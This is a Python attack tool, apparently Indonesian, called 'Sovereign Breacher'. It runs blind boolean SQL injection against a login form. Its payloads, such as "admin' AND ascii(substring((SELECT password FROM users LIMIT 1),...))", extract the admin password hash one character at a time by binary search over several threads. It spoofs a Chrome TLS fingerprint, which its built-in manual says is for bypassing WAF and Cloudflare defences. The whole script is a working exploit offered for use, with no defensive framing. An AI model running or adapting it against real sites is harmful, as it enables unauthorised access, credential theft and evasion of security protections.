import sys
import time
import random
import re
from concurrent.futures import ThreadPoolExecutor
from difflib import SequenceMatcher
from curl_cffi import requests # WAJIB: pip install curl_cffi
from colorama import Fore, Style, init

# Inisialisasi warna terminal
init(autoreset=True)

# === KONFIGURASI TARGET ===
URL = "TARGET"
MAX_THREADS = 3 
PASSWORD_LENGTH = 32

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Referer": URL
}

def show_readme():
    """Fungsi README On: Menampilkan manual teknis"""
    print(f"\n{Fore.CYAN}="*60)
    print(f"{Fore.WHITE}🔱 SOVEREIGN BREACHER - TECHNICAL MANUAL")
    print(f"{Fore.CYAN}="*60)
    print(f"{Fore.YELLOW}CORE FEATURES:")
    print("  [+] JA3 Impersonation : Bypassing WAF/Cloudflare Fingerprinting")
    print("  [+] Binary Search     : Optimized extraction O(log n)")
    print("  [+] Heuristic Match   : SequenceMatcher for dynamic content")
    print(f"\n{Fore.YELLOW}PARAMETERS:")
    print(f"  [>] Target  : {URL}")
    print(f"  [>] Threads : {MAX_THREADS}")
    print(f"{Fore.CYAN}="*60 + "\n")

def get_body_snippet(html):
    match = re.search(r'<body.*?>(.*?)</body>', html, re.S)
    return match.group(1) if match else html[:5000]

def get_similarity(text1, text2):
    return SequenceMatcher(None, text1, text2).ratio()

# === INTERACTIVE INTERFACE ===
print(f"{Fore.RED}🔱 THE SOVEREIGN BREACHER v2.0")
choice = input(f"{Fore.WHITE}[?] Tampilkan instruksi (README)? (y/n): ").lower()

if choice == 'y':
    show_readme()
    input(f"{Fore.GREEN}[>] Tekan ENTER untuk memulai kalibrasi...")

print(f"\n{Fore.BLUE}[*] Memulai Kalibrasi Sistem...")
base_session = requests.Session(impersonate="chrome124")

try:
    r_false = base_session.post(URL, data={"username": "admin' AND 1=0#", "password": "any"}, headers=HEADERS).text
    FALSE_BODY = get_body_snippet(r_false)

    r_true = base_session.post(URL, data={"username": "admin' AND 1=1#", "password": "any"}, headers=HEADERS).text
    TRUE_BODY = get_body_snippet(r_true)

    if get_similarity(FALSE_BODY, TRUE_BODY) > 0.99:
        print(f"{Fore.RED}[!] Warning: Konten identik. Cek kembali kerentanan target.")
except Exception as e:
    print(f"{Fore.RED}[!] Error Kalibrasi: {e}")
    sys.exit()

def crack_position(pos):
    low = 32
    high = 126
    found_char = "?"
    with requests.Session(impersonate="chrome124") as session:
        while low <= high:
            mid = (low + high) // 2
            payload = f"admin' AND ascii(substring((SELECT password FROM users LIMIT 1),{pos},1))>{mid}#"
            try:
                r = session.post(URL, data={"username": payload, "password": "any"}, headers=HEADERS, timeout=10)
                current_body = get_body_snippet(r.text)
                if get_similarity(current_body, TRUE_BODY) > get_similarity(current_body, FALSE_BODY):
                    low = mid + 1
                    found_char = chr(low)
                else:
                    high = mid - 1
                    found_char = chr(mid)
            except: break
    return found_char

# === EXECUTION ===
print(f"{Fore.CYAN}="*60)
print(f"{Fore.WHITE}🔱 THE SOVEREIGN BREACHER - FINAL VERSION 2026 🔱")
print(f"{Fore.CYAN}="*60)
print(f"[*] Target : {URL}")
print(f"[*] Config : {MAX_THREADS} Threads | Binary Search | JA3 Bypass")
print("-" * 60)

extracted_password = [""] * (PASSWORD_LENGTH + 1)

with ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
    futures = {executor.submit(crack_position, i): i for i in range(1, PASSWORD_LENGTH + 1)}
    print(f"{Fore.GREEN}[+] EXTRACTING HASH: ", end="", flush=True)
    for future in futures:
        char = future.result()
        print(f"{Fore.YELLOW}{char}", end="", flush=True)
        extracted_password[futures[future]] = char

print(f"\n\n{Fore.GREEN}[!!!] MISSION ACCOMPLISHED [!!!]")
print(f"{Fore.WHITE}[>] FINAL ADMIN HASH: {Fore.YELLOW}{''.join(extracted_password)}")
print(f"{Fore.CYAN}="*60)
